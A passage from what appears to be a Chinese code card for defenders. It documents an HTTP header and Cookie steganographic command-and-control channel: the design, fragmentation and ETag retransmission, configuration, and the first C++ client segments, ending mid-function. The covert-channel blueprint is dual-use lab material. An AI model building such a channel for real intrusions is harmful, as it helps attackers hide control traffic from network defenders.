# HTTP 头与 Cookie 隐写任务通道（R-C2X-56）
语言/运行时：C++17（MSVC x64 WinHTTP 客户端）+ Go 1.21+ `net/http` 服务端 ｜ 平台与架构：客户端 Windows 10/11 x64；服务端 Linux/Windows x64（仅本地回环或授权隔离靶场） ｜ 依赖与版本：MSVC 19.3x（VS 2022 17.x）、Windows SDK 10.0.22621（`winhttp.h`、`winhttp.lib`）、Go 1.21+ 标准库（`net/http`、`encoding/base64`、`encoding/json`、`hash/fnv`） ｜ 前提与权限：仅已授权隔离靶场、本地回环 `<C2_HOST>:<C2_PORT>` 与自建服务端；客户端普通用户权限，服务端可绑定该端口；直连、无上游代理缓冲或压缩 ｜ 动作：任务/结果 → 测试 XOR 或明文 → base64url 无填充 → 分片 → 上行 `WinHttpAddRequestHeaders(hRequest, "Cookie: <COOKIE_NAME>=<seq>.<b64>", -1, WINHTTP_ADDREQ_FLAG_ADD)` 或 `X-<HEADER_NAME>` → 服务端按 Cookie 名拆片、按 seq 重组并回 `Set-Cookie` / `ETag: "<b64>"` → 下一轮带 `If-None-Match` 回传 → 缺片或 seq 回绕请求重传 ｜ 占位符：`<C2_HOST>`、`<C2_PORT>`、`<URI>`、`<COOKIE_NAME>`、`<HEADER_NAME>`、`<CHUNK_CHARS>`、`<SESSION_ID>`、`<TEST_XOR_KEY>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡给出 HTTP 请求头与 Cookie 承载任务/结果的传输骨架，供防守方与学习者在隔离靶场复现「头字段隐写 + ETag/If-None-Match 往返」行为，并对照代理与主机遥测核对检测观测。客户端为 C++17 WinHTTP 单文件程序 `头部Cookie隐写通道.cpp`，服务端为 Go 1.21+ 单文件程序 `头部Cookie隐写通道.go`；两端编码、分片、长度上限与错误语义一致，不依赖第三方 C2 框架。

编码管线为「1 字节模式位 + 可选测试 XOR + base64url 无填充 + 定长分片」。模式位 `0x00` 表示明文、`0x01` 表示使用 `<TEST_XOR_KEY>` 重复异或；`<TEST_XOR_KEY>` 只是**测试占位符**，仅从 `CSKF_TEST_XOR_KEY` 或本地临时配置注入，无编译期默认宏、不入日志、不是密码学保护。每个分片写成 `<seq>.<b64>`：`<seq>` 为会话内 1–65535 循环的分片序号，`<b64>` 为 base64url 无填充片段；客户端按 `Cookie: <COOKIE_NAME>=<seq>.<b64>` 或 `X-<HEADER_NAME>: <seq>.<b64>` 上行，服务端按 Cookie 名或头名拆片、按 `seq` 重组。

下行由服务端在响应头中写入 `Set-Cookie: <COOKIE_NAME>=<seq>.<b64>` 与 `ETag: "<b64>"`（`<b64>` 是 `sid|down_round|total|have|hash8` 的 base64url 无填充编码）；客户端下一轮把该值原样放到 `If-None-Match: "<b64>"` 回传。服务端据 `have < total` 判定上一轮下行缺片并重发，据 `down_round` 回绕判定重传；上行缺片或 `seq` 回绕时服务端回 `409` + D02 `E_FRAG` 错误信封，客户端重新编码并以新 `seq` 重传。响应体恒为空（错误时仅 D03 `error` 信封），便于代理日志聚焦头字段特征。

边界：只写本机回环地址、自建测试服务与占位符；不写真实域名、公网 IP、密钥、令牌或外部服务地址；客户端**不执行命令、不创建进程、不写载荷文件**，服务端只把内存中的演示任务描述编码下发、不解释执行任务内容。配置注入、JSON Lines 日志、退出码与短码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法按 [写作规范](../../../../../项目文档/写作规范.md)。信封与分片口径参考 [协议与帧格式约定](../协议与帧格式约定.md)（D03）与 [server/API契约.md](../server/API契约.md)（D04）；传输层头字段承载属 D03 第 8.3 节约定的通道差异，在「预期行为与失败分支」逐条说明。本卡为静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`。

### 调用链关键约定与易错点

1. **上行头构造与长度预算**：客户端用 `WinHttpOpen(WINHTTP_ACCESS_TYPE_NO_PROXY) → WinHttpConnect → WinHttpOpenRequest(GET, "<URI>") → WinHttpSetTimeouts(5000,5000,5000,5000) → WinHttpAddRequestHeaders → WinHttpSendRequest → WinHttpReceiveResponse → WinHttpQueryHeaders(WINHTTP_QUERY_RAW_HEADERS_CRLF)`。`Cookie` 通道对每个分片调用 `WinHttpAddRequestHeaders(hRequest, "Cookie: <COOKIE_NAME>=<seq>.<b64>", -1, WINHTTP_ADDREQ_FLAG_ADD)`，首片用 `ADD`、后续片用 `ADD | WINHTTP_ADDREQ_FLAG_COALESCE_WITH_SEMICOLON` 以 `; ` 合并；`header` 通道用 `X-<HEADER_NAME>` 与 `COALESCE_WITH_COMMA` 合并（base64url 与 `.` 均不含逗号，故逗号是安全边界）。单 `name=value` ≤4096 字节、单请求总头 ≤16 KiB；`<CHUNK_CHARS>` 约束每个 `<b64>` 片段长度，不是整条头长度。超过预算时按 `E_FRAME` 拒绝发送（由操作方降低 `<CHUNK_CHARS>` 或分多轮发送），不静默截断。
2. **按 Cookie 名拆片与按 seq 重组**：服务端从 `Cookie` 头按 `;` 拆对，只取名称精确等于 `<COOKIE_NAME>` 的项；`header` 通道从 `X-<HEADER_NAME>` 按 `,` 拆项。每项按首个 `.` 分成十进制 `seq` 与 `<b64>`，拒绝非 base64url 字符、无填充符号 `=`、空片段与重复 `seq` 内容冲突。服务端维护每会话 `last_seq`：同一 `seq` 严格递增才接收；`seq <= last_seq` 且不在本轮重组中判为 `seq` 回绕或重放，回 `409` `E_FRAG` 要求重传；若本轮收到的 `seq` 存在缺口则回 `409` `E_FRAG` 并指出缺失序号。收到完整 1..N（允许 65535→1 回绕）后按 seq 拼接 base64url 再解码。
3. **下行 `Set-Cookie` 与 `ETag` 的语义**：服务端把演示任务编码分片，逐个 `w.Header().Add("Set-Cookie", "<COOKIE_NAME>=<seq>.<b64>")`，并写 `ETag: "<b64>"`，其中明文 token 为 `<SESSION_ID>|<down_round>|<total>|<have>|<hash8>`（`<hash8>` 为下行明文 FNV-1a 前 8 位十六进制），整体 base64url 无填充。`<have>` 是本轮实际发出的片数；`<have> < <total>` 表示下行不完整。响应体 `Content-Length: 0`，HTTP 状态码 200；客户端用 `WINHTTP_QUERY_RAW_HEADERS_CRLF` 一次取回全部响应头（WinHTTP 的 `WINHTTP_QUERY_SET_COOKIE` 只保证首条，不能依赖它拿全部分片）。
4. **`If-None-Match` 回传与缺片重传**：客户端把上一轮 `ETag` 值（不含引号）原样放入 `If-None-Match: "<b64>"`；若本地 `Set-Cookie` 分片有缺口则本轮不发送 `If-None-Match`，强制服务端重发。服务端校验 token 会话一致性与 `down_round`：token 解析失败或 `down_round` 与服务端当前轮不一致（含异常跃迁与回绕）时按 `E_FRAG` 重传；`have < total` 或缺 `If-None-Match` 时重发整批下行（新 `down_round` 与 `have=total`）；`have == total` 时视为客户端已确认，推进演示任务队列。因此 `ETag`/`If-None-Match` 在每个往返都高频出现，是可观测主特征。
5. **测试触发分支**：客户端 `--drop-frag N` 在单轮上行中故意省略第 N 片，触发服务端 `409` `E_FRAG` 缺片重传；`--force-wrap` 把起始 `seq` 设为 65534，跨两轮触发 65535→1 回绕检测。服务端 `--drop-down-frag N` 故意少发一片并在 ETag token 中写 `have < total`，触发下一轮 `If-None-Match` 重传。三者都是隔离靶场自检旋钮，默认关闭，不产生真实对抗代码。
6. **TLS 与代理前提**：本卡默认明文 HTTP 直连回环，客户端 `WINHTTP_ACCESS_TYPE_NO_PROXY` 不读取系统代理；D04 的 HTTPS 部署需加 `WINHTTP_FLAG_SECURE` 并导入自签测试 CA，本卡不提供跳过证书校验的开关。中间代理若重写 `Cookie` 或 `Set-Cookie`、合并同名头或缓冲响应头，会改变分片边界与 ETag 往返，复现时须直连、关闭压缩与头重写。

## 配置、占位符与日志

四层注入顺序为 `命令行 > CSKF_* 环境变量 > JSON 配置文件（--config / CSKF_CONFIG，默认 ./cskf.json）> 编译期默认宏`。显式指定的配置文件不存在或不可读退出 1（拒绝访问退出 4），默认路径不存在跳过文件层；JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象或超 1 MiB 退出 3（`E_JSON`）；字段类型不符退出 3（`E_VERIFY`）；格式或取值越界退出 1（`E_ARG`）。下表前 4 项与末 2 项为 D02 第 2 节固定占位符；`<COOKIE_NAME>`、`<HEADER_NAME>`、`<CHUNK_CHARS>`、`<TEST_XOR_KEY>` 为清单行指定的本卡扩展占位符，沿用 D02 第 3 节四层注入口径，尚未登记 D02 第 2 节（写卡时回填登记）；`<TEST_XOR_KEY>` 仅测试占位，无编译期宏，禁止真实密钥与入库配置。

| 占位符 | 类型与靶场默认值 | JSON 字段 | 环境变量 | 编译期宏 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- |
| `<C2_HOST>` | host，`127.0.0.1` | `c2_host` | `CSKF_C2_HOST` | `CSKF_C2_HOST_DEFAULT` | 客户端连接目标 / 服务端监听地址；仅回环或隔离网段，不含协议与端口 |
| `<C2_PORT>` | uint16，`8443` | `c2_port` | `CSKF_C2_PORT` | `CSKF_C2_PORT_DEFAULT` | 1–65535；两端一致 |
| `<URI>` | string，`/api/v1/headercookie` | `uri` | `CSKF_URI` | `CSKF_URI_DEFAULT` | 以 `/` 开头，1–256 字符，`[A-Za-z0-9._~/-]`，无连续 `//` |
| `<SESSION_ID>` | string，`a1b2c3d4e5f60718` | `session_id` | `CSKF_SESSION_ID` | `CSKF_SESSION_ID_DEFAULT` | `^[0-9a-f]{16}$`，两端一致，参与 ETag token |
| `<COOKIE_NAME>` | string，`lab_s` | `cookie_name` | `CSKF_COOKIE_NAME` | `CSKF_COOKIE_NAME_DEFAULT` | `[A-Za-z0-9_-]{1,64}`；上行 Cookie 与下行 Set-Cookie 共用的片名 |
| `<HEADER_NAME>` | string，`Lab-Transport` | `header_name` | `CSKF_HEADER_NAME` | `CSKF_HEADER_NAME_DEFAULT` | `[A-Za-z0-9-]{1,64}`；实际头名为 `X-<HEADER_NAME>`，非浏览器命名 |
| `<CHUNK_CHARS>` | uint32，`128` | `chunk_chars` | `CSKF_CHUNK_CHARS` | `CSKF_CHUNK_CHARS_DEFAULT` | 32–1024；每段 base64url 片段最大字符数；两端一致 |
| `<TEST_XOR_KEY>` | secret，空（明文模式） | `test_xor_key` | `CSKF_TEST_XOR_KEY` | 禁止（仅测试占位） | 仅测试 XOR；建议仅在会话中临时设置，长度 1–64 可打印 ASCII；不入源码、日志与入库配置 |
| `<CONFIG_FILE>` | path，`./cskf.json` | —（入口） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` 优先；显式指定缺失退出 1，UTF-8 无 BOM，≤1 MiB |
| `<LOG_LEVEL>` | enum，`INFO` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `DEBUG`/`INFO`/`WARN`/`ERROR`；低于阈值不写 |

客户端专有程序选项：`--channel cookie|header`（默认 `cookie`）、`--rounds <n>`（1–1000，默认 3）、`--drop-frag <n>`（0–32，默认 0，仅上行缺片测试）、`--force-wrap`（从 `seq=65534` 起发）、`--selftest`（只读配置与内存编解码自检，不联网）、`--help`。服务端专有选项：`--drop-down-frag <n>`（0–32，默认 0，仅下行缺片测试）、`--selftest`（只读自检，不监听）、`--help`。

隔离靶场 `cskf.json` 示例（合法 JSON，不含 `<TEST_XOR_KEY>` 与真实主机信息；两端共用）：

```json
{
  "c2_host": "127.0.0.1",
  "c2_port": 8443,
  "uri": "/api/v1/headercookie",
  "session_id": "a1b2c3d4e5f60718",
  "cookie_name": "lab_s",
  "header_name": "Lab-Transport",
  "chunk_chars": 128,
  "log_level": "INFO"
}
```
条件：仅在已授权隔离靶场临时目录使用；测试 XOR 通过当前会话 `CSKF_TEST_XOR_KEY` 注入，用完清除，含密钥或真实地址的配置不得入库。
检测/噪声：读取配置本身不产生网络行为；落盘时 Sysmon 11（FileCreate）仅在创建/写入瞬间留记录；`config.loaded` 只记合并后的模式与长度，不打印密钥、Cookie 或载荷。

两端结构化日志写到 `stderr`，每行一条 D02 第 4 节 JSON Lines（UTF-8 无 BOM、单条 ≤4 KiB、不写 `null` 占位）：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（客户端 `header-cookie-client`，服务端 `header-cookie-server`）、`event`、`session_id`、`task_id`、`rc`（0–4 分类值）、`msg`（单行 ≤256 字符）；可选 `err`（`E_*` 短码加原因）、`remote_addr`（`IP:端口`）、`bytes`、`duration_ms`。**不打印 `Cookie`、`Set-Cookie`、`ETag`、`If-None-Match` 与 `X-<HEADER_NAME>` 原值，不打印 `<TEST_XOR_KEY>` 与完整载荷**，只记片数、长度、`seq` 与摘要前 8 位。

虚构的往返流程日志示例（时间戳、会话与任务为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"header-cookie-client","event":"uplink.sent","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"Cookie channel sent: frags=2 seq=1..2 mode=xor","bytes":241,"duration_ms":11}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"header-cookie-server","event":"uplink.reassembled","session_id":"a1b2c3d4e5f60718","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"Cookie fragments reassembled and decoded","bytes":96}
{"ts":"2026-12-22T08:00:00.152Z","level":"INFO","component":"header-cookie-server","event":"etag.sent","session_id":"a1b2c3d4e5f60718","task_id":"0f1e2d3c4b5a6978","rc":0,"msg":"SET_COOKIE downlink frags=2 have=2/2 down_round=1"}
{"ts":"2026-12-22T08:00:00.410Z","level":"INFO","component":"header-cookie-client","event":"downlink.complete","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"downlink reassembled; If-None-Match cached for next round","bytes":96}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；可用 `jq -c .` 逐行校验。
检测/噪声：日志为本程序自产记录，不是系统遥测；缺片与回绕在客户端记 `uplink.retransmit`/`downlink.missing`，在服务端记 `frag.missing`/`etag.invalid`/`etag.resend`（均为实际事件名），`err` 只含 `E_*` 短码与原因。

| 退出码 | 短码 | 触发场景（两端程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 成功；约定轮次内上行重组与下行确认全部完成；服务端 SIGINT/SIGTERM 优雅关停 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值；`--rounds`/`--drop-frag`/`--force-wrap` 非法；显式 `--config` 缺失或不可读；`host`/`uri`/`session_id`/`cookie_name`/`header_name`/`chunk_chars` 格式或范围非法；服务端 `404` |
| 2 | `E_NET` / `E_TIMEOUT` / `E_RATE_LIMIT` / `E_INTERNAL` | DNS 失败、连接被拒或重置、WinHTTP `ERROR_WINHTTP_TIMEOUT`(12002) 与超时；连续 3 次 `429`/`503`；服务端绑定端口或启动失败（非权限）、未捕获异常 |
| 3 | `E_JSON` / `E_VERIFY` / `E_FRAME` / `E_FRAG` | JSON 语法错、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB（`E_JSON`）；字段类型不符、base64url 解码失败、模式位非法（`E_VERIFY`）；单头或总头超预算（`E_FRAME` 413）；上行/下行缺片、重复 seq 冲突、seq 回绕、ETag token 非法（`E_FRAG` 409）；客户端连续 3 次缺片重传仍失败 |
| 4 | `E_PERM` / `E_AUTH` | 配置文件或端口访问被拒；服务端校验会话 ID 与 ETag token 中 `sid` 不一致或请求头鉴权失败（`E_AUTH` 401） |

构建：`cl /nologo /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS 头部Cookie隐写通道.cpp winhttp.lib`（MSVC 19.3x、Windows SDK 10.0.22621，输出 `头部Cookie隐写通道.exe`）和 `go build -o 头部Cookie隐写通道.server 头部Cookie隐写通道.go`（Go 1.21+）；编译产物不提交。

校验：`头部Cookie隐写通道.exe --selftest` 与 `头部Cookie隐写通道.server --selftest` 只读核对配置与内存编解码（均为退出 0），`jq -e . cskf.json >/dev/null` 校验示例配置，`go vet 头部Cookie隐写通道.go` 静态检查服务端。

## 代码单元

下方按职责分为 12 段：第 1–6 段按序拼合（去掉各块首行段标注注释）得 `头部Cookie隐写通道.cpp`；第 7–12 段按序拼合得 `头部Cookie隐写通道.go`。两段源码各自是可独立编译的单文件程序，段边界落在函数边界。

### 1. 客户端文件头、靶场宏、错误类型与日志辅助

本段给出 C++17 客户端的编译前提、头文件、靶场默认宏、长度上限常量、配置与分片数据结构，以及 D02 第 4 节 JSON Lines 日志与时间戳/摘要辅助。所有默认地址均为回环值，配置与密钥在运行时合并，不硬编码真实值。

```cpp
// 头部Cookie隐写通道.cpp 第 1/6 段：文件头、靶场宏、错误类型与日志辅助
// 用途：R-C2X-56 客户端，用 Cookie 或 X-<HEADER_NAME> 分片承载任务/结果；仅隔离靶场。
// 输入：命令行 / CSKF_* 环境变量 / JSON 配置 / 编译期宏；输出：stderr 上 D02 JSON Lines。
// 边界：不执行命令、不写载荷文件；<TEST_XOR_KEY> 仅测试占位，无编译期默认宏。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // WinHTTP 同步 API 所需最低系统版本（Windows 10）
#endif
#include <windows.h>
#include <winhttp.h>
#pragma comment(lib, "winhttp.lib")  // 链接系统库，避免第三方依赖
#include <algorithm>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <fstream>
#include <map>
#include <set>
#include <string>
#include <vector>
// D02 第 6.1 节编译期默认宏：仅隔离靶场示例值，真实地址、密钥不得编译进源码。
#ifndef CSKF_C2_HOST_DEFAULT
#define CSKF_C2_HOST_DEFAULT "127.0.0.1"
#endif
#ifndef CSKF_C2_PORT_DEFAULT
#define CSKF_C2_PORT_DEFAULT 8443
#endif
#ifndef CSKF_URI_DEFAULT
#define CSKF_URI_DEFAULT "/api/v1/headercookie"
#endif
#ifndef CSKF_SESSION_ID_DEFAULT
#define CSKF_SESSION_ID_DEFAULT "a1b2c3d4e5f60718"
#endif
#ifndef CSKF_COOKIE_NAME_DEFAULT
#define CSKF_COOKIE_NAME_DEFAULT "lab_s"
#endif
#ifndef CSKF_HEADER_NAME_DEFAULT
#define CSKF_HEADER_NAME_DEFAULT "Lab-Transport"
#endif
#ifndef CSKF_CHUNK_CHARS_DEFAULT
#define CSKF_CHUNK_CHARS_DEFAULT 128
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
// 长度与序号上限：单 Cookie 约 4 KiB、总头约 16 KiB；seq 在 1..65535 循环。
constexpr size_t kMaxCookieBytes = 4096;
constexpr size_t kMaxHeaderBytes = 16384;
constexpr uint32_t kSeqMax = 65535;
// CardError：受控异常，code 为 D02 第 5.1 节退出码，shortCode 为第 5.2 节短码。
struct CardError : std::exception {
    int code;
    const char* shortCode;
    std::string detail;
    CardError(int c, const char* sc, std::string d) : code(c), shortCode(sc), detail(std::move(d)) {}
};
// Cfg：四层合并后的最终配置；xor_key 为空表示明文模式，非空表示测试 XOR 模式。
struct Cfg {
    std::string host = CSKF_C2_HOST_DEFAULT, uri = CSKF_URI_DEFAULT, sid = CSKF_SESSION_ID_DEFAULT;
    std::string cookie_name = CSKF_COOKIE_NAME_DEFAULT, header_name = CSKF_HEADER_NAME_DEFAULT;
    std::string xor_key, log_level = CSKF_LOG_LEVEL_DEFAULT, channel = "cookie";
    std::string cfg_path = CSKF_CONFIG_DEFAULT;
    uint16_t port = CSKF_C2_PORT_DEFAULT;
    uint32_t chunk_chars = CSKF_CHUNK_CHARS_DEFAULT, rounds = 3;
    int drop_frag = 0;
    bool cfg_explicit = false, selftest = false, force_wrap = false, help = false;
};
// Fragment：一个分片；seq 为会话内 1..65535 循环序号，b64 为 base64url 无填充片段。
struct Fragment { uint32_t seq; std::string b64; };
int g_logRank = 1;  // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR，配置合并后更新
std::string g_sid = CSKF_SESSION_ID_DEFAULT;  // 日志 session_id 字段，配置合并后更新
// levelOf：把日志级别名映射为阈值 0..3；返回 -1 表示非法枚举（E_ARG）。
int levelOf(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    if (!std::strcmp(s, "ERROR")) return 3;
    return -1;
}
// nextSeq：分片序号循环递增，到 65535 后回绕到 1；用于生成与连续性校验。
uint32_t nextSeq(uint32_t s) { return s >= kSeqMax ? 1u : s + 1u; }
// toWide：把 ASCII 头文本与配置字符串转为 UTF-16，供 WinHTTP 宽字符 API 使用。
std::wstring toWide(const std::string& s) { return std::wstring(s.begin(), s.end()); }
// jesc：按 RFC 8259 转义日志字符串，防止引号或控制字符破坏 JSON Lines 单行结构。
std::string jesc(const std::string& s) {
    std::string o;
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { o += '\\'; o += static_cast<char>(c); }
        else if (c >= 0x20) o += static_cast<char>(c);
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); o += b; }
    }
    return o;
}
// utcNow：生成 RFC 3339 UTC 毫秒时间戳（带 Z）；GetSystemTime 直接给 UTC，无需时区换算。
std::string utcNow() {
    SYSTEMTIME st; GetSystemTime(&st);
    char b[40];
    std::snprintf(b, sizeof(b), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",
                  st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, st.wMilliseconds);
    return b;
}
// fnv1a8：对文本求 FNV-1a 64 位摘要并取前 8 位十六进制；仅用于日志关联，不打印原文。
std::string fnv1a8(const std::string& s) {
    uint64_t h = 14695981039346656037ULL;
    for (unsigned char c : s) { h ^= c; h *= 1099511628211ULL; }
    char b[16]; std::snprintf(b, sizeof(b), "%08llx", static_cast<unsigned long long>(h >> 32));
    return b;
}
// emitLog：输出 D02 第 4 节 JSON Lines 到 stderr；固定字段必出，可选字段按实参出现。
// 失败分支：低于阈值直接丢弃；msg 限长 256 字节；写失败不影响退出码；绝不打印 Cookie 与密钥。
void emitLog(int lvl, const char* levelName, const char* ev, int rc, const std::string& msg,
             const std::string& err = "", const std::string& remote = "", int bytes = -1) {
    if (lvl < g_logRank) return;
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"header-cookie-client\",\"event\":\"" + ev +
        "\",\"session_id\":\"" + jesc(g_sid) + "\",\"task_id\":\"\",\"rc\":" +
        std::to_string(rc) + ",\"msg\":\"" + jesc(msg.substr(0, 256)) + "\"";
    if (!err.empty()) line += ",\"err\":\"" + jesc(err.substr(0, 256)) + "\"";
    if (!remote.empty()) line += ",\"remote_addr\":\"" + jesc(remote) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    std::fwrite((line + "}\n").data(), 1, line.size() + 2, stderr);
    std::fflush(stderr);
}
```
条件：见卡头前提；本段以 MSVC 19.3x x64、Windows SDK 10.0.22621 编译，编译期宏均为靶场默认值。
检测/噪声：无独立行为，随主流程（配置合并与请求收发）触发；本段仅有声明与日志函数，不产生网络或文件事件。

### 2. 客户端四层配置合并、JSON 解析与校验

本段实现命令行、`CSKF_*` 环境变量、JSON 配置文件与编译期宏的四层合并，并对主机、端口、URI、会话 ID、Cookie/头名、`<CHUNK_CHARS>` 和日志级别做格式与范围校验。JSON 解析拒绝 BOM、重复键、非 UTF-8、顶层非对象与超 1 MiB 输入，错误按 D02 分派 `E_ARG`/`E_JSON`/`E_VERIFY`。

```cpp
// 头部Cookie隐写通道.cpp 第 2/6 段：四层配置合并、严格 JSON 解析与校验
// 输入：argc/argv、CSKF_* 环境变量、UTF-8 JSON 文件；输出：填充后的 Cfg 与 g_logRank。
// 失败分支：命令行/格式/越界退出 1(E_ARG)，JSON 非法退出 3(E_JSON)，类型不符退出 3(E_VERIFY)。
static std::string trimStr(const std::string& s) {
    size_t a = 0, b = s.size();
    while (a < b && std::isspace(static_cast<unsigned char>(s[a]))) ++a;
    while (b > a && std::isspace(static_cast<unsigned char>(s[b - 1]))) --b;
    return s.substr(a, b - a);
}
static std::string lowerStr(std::string s) {
    for (char& c : s) c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
    return s;
}
static bool validUtf8(const std::string& s) {  // 拒绝截断、超长编码与孤立代理项
    for (size_t i = 0; i < s.size();) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 : (c & 0xF8) == 0xF0 ? 4 : 0;
        if (!n || i + n > s.size()) return false;
        for (size_t k = 1; k < n; ++k) if ((static_cast<unsigned char>(s[i + k]) & 0xC0) != 0x80) return false;
        unsigned char c1 = static_cast<unsigned char>(s[i + 1]);
        if ((n == 2 && c < 0xC2) || (n == 3 && c == 0xE0 && c1 < 0xA0) || (n == 3 && c == 0xED && c1 >= 0xA0) ||
            (n == 4 && c == 0xF0 && c1 < 0x90) || (n == 4 && c == 0xF4 && c1 >= 0x90)) return false;
        i += n;
    }
    return true;
}
// parseJsonObject：最小严格 JSON 对象解析，值支持 string/number/bool/null；拒绝重复键与尾随内容。
static std::map<std::string, std::string> parseJsonObject(const std::string& s, int& errCode) {
    std::map<std::string, std::string> kv;
    errCode = 0;
    if (s.size() > 1048576 || s.compare(0, 3, "\xEF\xBB\xBF") == 0 || !validUtf8(s)) { errCode = 3; return kv; }
    size_t i = 0;
    auto ws = [&]() { while (i < s.size() && std::isspace(static_cast<unsigned char>(s[i]))) ++i; };
    auto str = [&](std::string& out) -> bool {
        if (i >= s.size() || s[i] != '"') return false;
        ++i; out.clear();
        while (i < s.size() && s[i] != '"') {
            if (static_cast<unsigned char>(s[i]) < 0x20) return false;
            if (s[i] == '\\') {
                if (++i >= s.size()) return false;
                char e = s[i++];
                if (e == '"' || e == '\\' || e == '/') out += e;
                else if (e == 'n') out += '\n'; else if (e == 'r') out += '\r';
                else if (e == 't') out += '\t'; else if (e == 'u') {
                    if (i + 4 > s.size()) return false;
                    unsigned v = 0;
                    for (int k = 0; k < 4; ++k) {
                        char h = s[i++]; v <<= 4;
                        if (h >= '0' && h <= '9') v |= h - '0';
                        else if (h >= 'a' && h <= 'f') v |= h - 'a' + 10;
                        else if (h >= 'A' && h <= 'F') v |= h - 'A' + 10;
                        else return false;
                    }
                    if (v < 0x80) out += static_cast<char>(v);
                    else { out += static_cast<char>(0xC0 | (v >> 6)); out += static_cast<char>(0x80 | (v & 0x3F)); }
                } else return false;
            } else out += s[i++];
        }
        return i < s.size() && s[i++] == '"';
    };
    ws();
    if (i >= s.size() || s[i++] != '{') { errCode = 3; return kv; }
    ws();
    if (i < s.size() && s[i] == '}') { ++i; ws(); if (i != s.size()) errCode = 3; return kv; }
    while (true) {
        ws(); std::string k;
        if (!str(k) || kv.count(k)) { errCode = 3; return kv; }
        ws(); if (i >= s.size() || s[i++] != ':') { errCode = 3; return kv; }
        ws(); std::string v;
        if (i < s.size() && s[i] == '"') { if (!str(v)) { errCode = 3; return kv; } }
        else {
            size_t j = i;
            while (j < s.size() && s[j] != ',' && s[j] != '}' && !std::isspace(static_cast<unsigned char>(s[j]))) ++j;
            v = s.substr(i, j - i); i = j;
            if (v.empty() || v.find_first_not_of("0123456789.-+eEtrufalsn") != std::string::npos) { errCode = 3; return kv; }
        }
        kv[k] = v; ws();
        if (i < s.size() && s[i] == ',') { ++i; continue; }
        if (i < s.size() && s[i] == '}') { ++i; break; }
        errCode = 3; return kv;
    }
    ws();
    if (i != s.size()) errCode = 3;
    return kv;
}
// loadConfig：按 CLI > env > JSON > 宏合并配置并校验；fromCli 保证命令行不被低优先级层覆盖。
static std::string loadConfig(int argc, char** argv, Cfg& c) {
    std::set<std::string> fromCli;  // 记录命令行显式设置的字段，后续层不得覆盖
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        if (a == "--help") { c.help = true; return "INFO"; }
        if (a == "--selftest") { c.selftest = true; continue; }
        if (a == "--force-wrap") { c.force_wrap = true; continue; }
        auto need = [&](const char* opt) -> std::string {
            if (i + 1 >= argc) throw CardError(1, "E_ARG", "missing value for option");
            return argv[++i];
        };
        if (a == "--config") { c.cfg_path = need("--config"); c.cfg_explicit = true; fromCli.insert("cfg_path"); }
        else if (a == "--host") { c.host = need("--host"); fromCli.insert("host"); }
        else if (a == "--port") { c.port = static_cast<uint16_t>(std::strtoul(need("--port").c_str(), nullptr, 10)); fromCli.insert("port"); }
        else if (a == "--uri") { c.uri = need("--uri"); fromCli.insert("uri"); }
        else if (a == "--session-id") { c.sid = need("--session-id"); fromCli.insert("sid"); }
        else if (a == "--cookie-name") { c.cookie_name = need("--cookie-name"); fromCli.insert("cookie_name"); }
        else if (a == "--header-name") { c.header_name = need("--header-name"); fromCli.insert("header_name"); }
        else if (a == "--chunk-chars") { c.chunk_chars = static_cast<uint32_t>(std::strtoul(need("--chunk-chars").c_str(), nullptr, 10)); fromCli.insert("chunk_chars"); }
        else if (a == "--log-level") { c.log_level = need("--log-level"); fromCli.insert("log_level"); }
        else if (a == "--channel") { c.channel = need("--channel"); fromCli.insert("channel"); }
        else if (a == "--rounds") { c.rounds = static_cast<uint32_t>(std::strtoul(need("--rounds").c_str(), nullptr, 10)); fromCli.insert("rounds"); }
        else if (a == "--drop-frag") { c.drop_frag = std::atoi(need("--drop-frag").c_str()); fromCli.insert("drop_frag"); }
        else throw CardError(1, "E_ARG", "unknown option");
    }
